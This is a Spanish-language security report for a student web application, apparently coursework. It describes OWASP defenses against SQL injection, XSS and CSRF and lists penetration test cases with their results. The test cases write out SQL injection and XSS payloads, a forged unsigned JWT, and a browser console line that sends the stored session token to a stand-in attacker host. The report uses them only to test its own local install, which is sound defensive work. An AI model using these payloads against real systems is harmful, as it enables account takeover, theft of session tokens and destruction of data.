# Protección OWASP y pruebas de penetración · PEI

Rúbrica: **Unidad III · Hacking ético y vulnerabilidades**. Cubre:

- protección verificable contra inyección SQL, XSS (escape y CSP) y CSRF;
- guía de pruebas de penetración con antes, prueba y mitigación.

| Dato | Valor |
|---|---|
| Sistema probado | PEI en el equipo de desarrollo: API `http://localhost:8080`, frontend `http://localhost:5173` |
| Tipo de prueba | Caja gris: código disponible y cuentas demo de cada rol |
| Herramientas | `backend/scripts/pentest_owasp.ps1` (automatizado), navegador (DevTools), `curl.exe`, `docs/seguridad/pruebas/csrf_atacante.html` |
| Referencia | OWASP Top 10 (2021): A01, A02, A03, A05, A07 |
| Regla | Solo contra una instalación propia. Nunca contra servidores de la universidad ni de terceros |

## 1. Cómo está protegido PEI

### 1.1 Inyección SQL (A03)

| Defensa | Dónde | Detalle |
|---|---|---|
| **Consultas parametrizadas en todo el backend** | Todos los `internal/*/service.go` | Solo `database/sql` con `?`, sin ORM y sin concatenar valores. Ejemplo: `tx.QueryRowContext(ctx, "… WHERE email = ?", email)` en `internal/auth/store_mysql.go` |
| Filtros y búsquedas dinámicos sin concatenar datos | `internal/proyectos/service.go:264`, `usuarios/service.go:126`, `eventos/service.go:160` | El texto del `WHERE` se arma **solo con fragmentos fijos** (`p.nombre LIKE ?`) y el valor del usuario va como parámetro |
| `UPDATE` dinámicos con columnas fijas | `internal/usuarios/service.go:831` | Tabla, llave y columnas son constantes del código; los valores van como `?` |
| Orden (`ORDER BY`) con lista cerrada | `internal/proyectos/handler.go` (`orden`) | Solo `puntaje`, `fecha_registro` o `nombre`; cualquier otro valor da **422** |
| Identificadores numéricos | `internal/httpx/params.go` → `PathID`, `QueryInt64` | `/proyectos/1 OR 1=1` no es un número y se rechaza antes de llegar a SQL |
| Una sentencia por llamada | `internal/platform/mysqldb/mysqldb.go` (`MultiStatements = false`) | `'; DROP TABLE …` no se puede apilar |
| Sin detalles del error | `internal/apperr`, `internal/httpx/respond.go` | Un error de MySQL nunca llega al cliente: se traduce a un código genérico y la causa solo va al log |
| Mínimo privilegio | `db/mysql/usuario_app_opcional.sql` | La API usa `sei_app`, que solo tiene SELECT, INSERT, UPDATE y DELETE (desde el 2026-12-08; `TestMySQLMinimoPrivilegio`). Aunque hubiera una inyección, no podría borrar tablas, crear usuarios ni leer archivos del servidor |

### 1.2 XSS (A03)

| Defensa | Dónde | Detalle |
|---|---|---|
| **Escape automático en la interfaz** | `frontend/src/App.vue` | Vue escapa todo lo que se muestra con `{{ }}` y los atributos `:attr`. No hay `v-html` con datos de usuario; el único `v-html` (`components/AppIcon.vue`) pinta iconos SVG fijos del código |
| **CSP en el frontend** (nueva) | `frontend/csp.js` y `frontend/vite.config.js` | `<meta http-equiv="Content-Security-Policy">` en desarrollo y en la compilación. `script-src 'self'` sin `unsafe-inline` ni `unsafe-eval`; `connect-src` solo hacia la app y la API, así que aunque se inyectara HTML no se podrían enviar los tokens a otro servidor |
| **CSP en la API** (nueva) | `internal/httpx/middleware.go` (`APICSP`) | `default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'` en todas las respuestas JSON |
| CSP de Swagger (nueva) | `api/embed.go` (`DocsCSP`), `api/swagger-init.js` | Se quitó el script en línea de `swagger.html`; `/docs` solo permite scripts propios y de unpkg |
| Tipo de contenido explícito | `internal/httpx/respond.go`, `middleware.go` | `Content-Type: application/json` + `X-Content-Type-Options: nosniff`: el navegador nunca interpreta una respuesta como HTML |
| URLs validadas | `internal/auth/service.go` (`validatePhotoURL`), `internal/eventos/service.go:443` (`url_bases`) | Solo `http(s)://` o rutas locales; `javascript:alert(1)` da **422** |
| Evidencias aisladas | `internal/proyectos/handler.go:388`, `storage.go` | El tipo se detecta por el contenido (un HTML renombrado a `.pdf` se rechaza); la descarga va con CSP `sandbox` y `nosniff` |

**Riesgo residual (R05).** Los tokens se guardan en `localStorage` (`frontend/src/api.js`), así que un XSS que lograra ejecutarse podría leerlos. Las CSP de arriba impiden ejecutar el script inyectado y enviar el token fuera. El access token dura 1 hora, y si se reutiliza un refresh token robado, se revocan todas las sesiones. Cambiarlo a cookies `HttpOnly` requeriría rediseñar la autenticación y entonces sí habría que agregar protección CSRF. Queda como mejora futura.

### 1.3 CSRF

| Defensa | Dónde | Detalle |
|---|---|---|
| **La sesión no usa cookies** | `internal/auth/handler.go`, `frontend/src/api.js` | La API solo acepta la sesión en la cabecera `Authorization: Bearer`, que el frontend agrega con JavaScript. El navegador **no la adjunta sola** a peticiones de otro sitio, así que un formulario o una imagen desde una página atacante llega sin sesión y recibe **401** |
| Sin `Set-Cookie` | Todo el backend | Ningún endpoint crea cookies, así que no hay nada que el navegador pueda enviar automáticamente |
| CORS con lista fija | `internal/httpx/middleware.go` (`CORS`), `SEI_CORS_ORIGINS` | Solo `http://localhost:5173` (o los orígenes configurados) puede leer respuestas; `*` está prohibido en producción (`config.go`) |
| El token no se comparte entre sitios | Navegador | `localStorage` es por origen: una página atacante no puede leer el de PEI |

**Por qué no hay tokens CSRF ni `SameSite`.** Esas defensas protegen la sesión basada en **cookies**. PEI no usa cookies, así que no hay credencial que un sitio ajeno pueda hacer enviar. La protección equivalente es la cabecera `Authorization`, que la política del mismo origen impide falsificar. La prueba P7 lo demuestra.

## 2. Casos de prueba (antes, prueba y mitigación)

En cada caso, **Antes** describe el ataque y qué pasaría en un sistema vulnerable. Para la CSP también describe el estado real de PEI antes de esta unidad. **Prueba** es lo que se ejecuta y **Mitigación**, el control que lo detiene.

Para ejecutar las pruebas automáticas, con la API corriendo en otra terminal:

```powershell
cd $HOME\Documents\Taltech_PEI\backend
.\scripts\pentest_owasp.ps1                 # 27 pruebas (una se omite sin -FuerzaBruta); deja el reporte en docs\seguridad\reportes\PENTEST_….md
.\scripts\pentest_owasp.ps1 -FuerzaBruta    # además bloquea estudiante3@pei.demo por 15 minutos
```

Entre una ejecución y otra, espera un minuto: el script inicia sesión varias veces y el límite de 20 por minuto por IP también aplica a él.

### P1 · Inyección SQL en el inicio de sesión

| | |
|---|---|
| **Antes** | Con un código vulnerable como `"SELECT * FROM usuarios WHERE email='" + email + "' AND password='" + pass + "'"`, el correo `admin@pei.demo'-- ` comenta la comprobación de la contraseña y entra como administrador |
| **Prueba** | `POST /api/v1/auth/login` con `{"email":"admin@pei.demo'-- ","password":"x"}`, `' OR '1'='1` y `UNION SELECT` (pruebas 1 a 3 del script) |
| **Esperado** | **401** «Correo o contraseña incorrectos», sin token y sin texto de MySQL |
| **Mitigación** | `UserByEmail` busca con `WHERE u.email = ?` (`internal/auth/store_mysql.go`): el payload se compara como texto literal; además la contraseña se verifica con bcrypt en Go, no en SQL |

### P2 · Inyección SQL en búsquedas y filtros

| | |
|---|---|
| **Antes** | `… WHERE nombre LIKE '%" + q + "%'` permitiría `%' OR 1=1 -- ` (ver proyectos ajenos) o `UNION SELECT password_hash …` (robar hashes) |
| **Prueba** | `GET /api/v1/proyectos?q=' OR '1'='1` como estudiante; `GET /api/v1/usuarios?q=%' UNION SELECT password_hash …` como admin; `orden=nombre; DROP TABLE proyectos`; `/proyectos/1 OR 1=1` |
| **Esperado** | **200 con 0 resultados** en las búsquedas (nadie se llama así), **422** en el orden y **404** en la ruta; ningún `$2a$` en la respuesta |
| **Mitigación** | `p.nombre LIKE ?` con el valor como parámetro (`proyectos/service.go:264`); orden con lista cerrada; `PathID` solo acepta enteros |

### P3 · Consultas apiladas (`DROP TABLE`)

| | |
|---|---|
| **Antes** | Con `multiStatements=true` y concatenación, `1'; DROP TABLE eventos; -- ` borraría la tabla |
| **Prueba** | `GET /api/v1/eventos?q=1'; DROP TABLE eventos; -- ` y luego listar eventos |
| **Esperado** | El número de eventos es igual antes y después |
| **Mitigación** | Parámetros + `MultiStatements = false` (`platform/mysqldb/mysqldb.go`) |

### P4 · XSS almacenado (nombre de usuario)

| | |
|---|---|
| **Antes** | Si la interfaz insertara el nombre con `innerHTML` o `v-html`, un nombre `<img src=x onerror=alert(document.cookie)>` ejecutaría código en el navegador de cada persona que lo viera (por ejemplo, el administrador en la lista de usuarios) |
| **Prueba** | Script: `PATCH /api/v1/auth/me` con ese nombre, revisar las cabeceras y restaurar el nombre. **Manual:** desde la app, en Perfil, guarda ese nombre y abre Perfil y la lista de usuarios como admin |
| **Esperado** | La API lo devuelve como JSON con `nosniff` y CSP `default-src 'none'`; en la app se ve **como texto**, sin alerta |
| **Mitigación** | Escape de Vue `{{ }}`; sin `v-html` con datos; CSP de la API y del frontend |

### P5 · Inyección de script en la página (CSP del frontend)

| | |
|---|---|
| **Antes (estado real hasta esta unidad)** | El frontend no tenía CSP. Si un fallo futuro permitiera insertar HTML, un `<img onerror>` o `<script>` se ejecutaría y podría enviar `localStorage` a otro servidor |
| **Prueba** | Abre la app (`npm run dev`), DevTools → Consola, y ejecuta:<br>`document.body.insertAdjacentHTML('beforeend','<img src=x onerror="alert(1)">')`<br>`fetch('https://atacante.example/robar?t='+localStorage.getItem('pei.session.v1'))` |
| **Esperado** | No aparece ninguna alerta; la consola muestra *«Refused to execute inline event handler because it violates the following Content Security Policy directive…»* y *«Refused to connect to 'https://atacante.example/…'»* |
| **Mitigación** | `frontend/csp.js`: `script-src 'self'` y `connect-src 'self' <API>` |
| **Verificado** | 2026-12-08, en Chrome sin interfaz con la versión compilada: la app carga sin violaciones en `/`, `/login` y `/recuperar`; los 6 intentos inyectados (script en línea, `onerror`, enlace `javascript:`, script externo, `fetch` y beacon a otro dominio) se bloquearon y **no se ejecutó ninguno** |

### P6 · Cabeceras de seguridad y CSP de la API

| | |
|---|---|
| **Antes (estado real)** | La API enviaba `nosniff`, `X-Frame-Options` y `Referrer-Policy`, pero no CSP; Swagger tenía un script en línea |
| **Prueba** | `curl.exe -I http://localhost:8080/api/v1/eventos` y `curl.exe -I http://localhost:8080/docs` |
| **Esperado** | `Content-Security-Policy: default-src 'none'; frame-ancestors 'none'; …` en la API y la política de Swagger en `/docs`; `/docs` sigue funcionando |
| **Mitigación** | `SecurityHeaders` + `APICSP`; `DocsCSP` y `swagger-init.js`. Prueba automática: `TestContentSecurityPolicy` (`internal/server/server_test.go`) |

### P7 · CSRF desde un sitio atacante

| | |
|---|---|
| **Antes** | En un sistema con sesión en cookie, una página ajena con un formulario oculto que apunta a `POST /api/v1/eventos` crearía eventos con la sesión de la víctima |
| **Prueba** | Inicia sesión en PEI y, en otra pestaña, abre `docs/seguridad/pruebas/csrf_atacante.html`. El script además prueba `POST` sin token desde `Origin: https://atacante.example` y la verificación previa de CORS |
| **Esperado** | 1) El iframe muestra **401** `no_autenticado`; 2) la consola muestra el bloqueo de CORS; 3) la página no ve el `localStorage` de PEI. No se crea ningún evento |
| **Mitigación** | Sesión en `Authorization: Bearer`, sin cookies; CORS con lista fija |

### P8 · Control de acceso (A01): rol sin permiso e IDOR

| | |
|---|---|
| **Antes** | Si la API solo ocultara botones en la interfaz, un estudiante podría llamar `GET /api/v1/usuarios` o pedir `GET /api/v1/proyectos/{id}` de otro equipo cambiando el número |
| **Prueba** | Script: sin token, `GET /proyectos` → 401; con token de estudiante: `/usuarios`, `/auditoria` y `POST /eventos` → 403; proyecto ajeno → 404 |
| **Mitigación** | `Guard` y permisos por bits en cada ruta (`auth/middleware.go`, `permissions.go`); visibilidad por integrante o evaluador (`proyectos/service.go`); matriz de 93 operaciones × roles en `server/rbac_test.go` |

### P9 · Manipulación del token (A02/A07)

| | |
|---|---|
| **Antes** | Una implementación de JWT que acepte `alg: none` o no verifique la firma permite cambiar `rol` y `grants` y convertirse en administrador |
| **Prueba** | Script: token con `{"alg":"none"}` y token con `rol=administrador, grants=2047` conservando la firma original |
| **Esperado** | **401** en ambos |
| **Mitigación** | `internal/auth/jwt.go`: solo acepta HS256 y compara la firma HMAC en tiempo constante; pruebas en `jwt_test.go` |

### P10 · Fuerza bruta (A07)

Ver `REGISTRO_ACCESOS_Y_FUERZA_BRUTA.md`, sección 2.2, o ejecutar el script con `-FuerzaBruta`. Esperado: 401 ×4, **429** al quinto intento y 429 incluso con la contraseña correcta.

### P11 · Subida de archivo malicioso (manual)

| | |
|---|---|
| **Antes** | Si el tipo se decidiera por la extensión, un `ataque.html` renombrado a `ataque.pdf` se serviría como página y ejecutaría scripts en el dominio de la API |
| **Prueba** | Como integrante de un proyecto en registro, sube un archivo de texto con `<script>alert(1)</script>` renombrado a `.pdf` |
| **Esperado** | **422** «Tipo de archivo no permitido.» |
| **Mitigación** | `internal/proyectos/storage.go` detecta el tipo por los primeros bytes; la descarga va con CSP `sandbox` |

## 3. Resultados

| Ejecución | Mitigados | Vulnerables | Omitidos | Reporte |
|---|---|---|---|---|
| 2026-12-08 20:35 · **antes:** API compilada sin la CSP de esta unidad | 23 | **3** (#11 XSS almacenado, #13 CSP de Swagger y #14 cabeceras: falta `Content-Security-Policy`) | 1 | `reportes/PENTEST_20261208_2035.md` |
| 2026-12-08 20:37 · **después:** API reiniciada con `APICSP` y `DocsCSP` | **26** | **0** | 1 (fuerza bruta: se ejecuta con `-FuerzaBruta`) | `reportes/PENTEST_20261208_2037.md` |
| 2026-12-08 20:57 · completo con `-FuerzaBruta` (API con `sei_app`) | **27** | **0** | 0 | `reportes/PENTEST_20261208_2057.md` |

| Prueba manual | Resultado | Evidencia |
|---|---|---|
| P4 XSS en la interfaz | | 📸 |
| P5 CSP en la consola del navegador | | 📸 |
| P6 Swagger sigue funcionando con CSP | ✅ 2026-12-08: `/docs` carga con la nueva política | 📸 |
| P7 Página atacante CSRF | | 📸 |
| P11 Archivo disfrazado | | 📸 |

## 4. Evidencias para la bitácora

> 📸 **Evidencia 1:** la consola con la salida de `pentest_owasp.ps1`, mostrando todos los `[OK]` y el resumen.
>
> 📸 **Evidencia 2:** el reporte `docs/seguridad/reportes/PENTEST_….md` abierto.
>
> 📸 **Evidencia 3 (P4):** el perfil o la lista de usuarios mostrando `<img src=x onerror=…>` como texto.
>
> 📸 **Evidencia 4 (P5):** DevTools → Consola con los mensajes «Refused to execute…» y «Refused to connect…».
>
> 📸 **Evidencia 5 (P6, antes y después):** `curl.exe -I` a la API sin la línea `Content-Security-Policy` (commit anterior) y con ella (actual).
>
> 📸 **Evidencia 6 (P7):** la página `csrf_atacante.html` con el 401 en el iframe y el bloqueo de CORS en la consola.
>
> 📸 **Evidencia 7:** `go test ./internal/server/ -run ContentSecurityPolicy -v` y `npm test` en `frontend` con `PASS`.
>
> 🔗 **Enlace GitHub:** `backend/internal/httpx/middleware.go`, `frontend/csp.js` y `backend/scripts/pentest_owasp.ps1`.
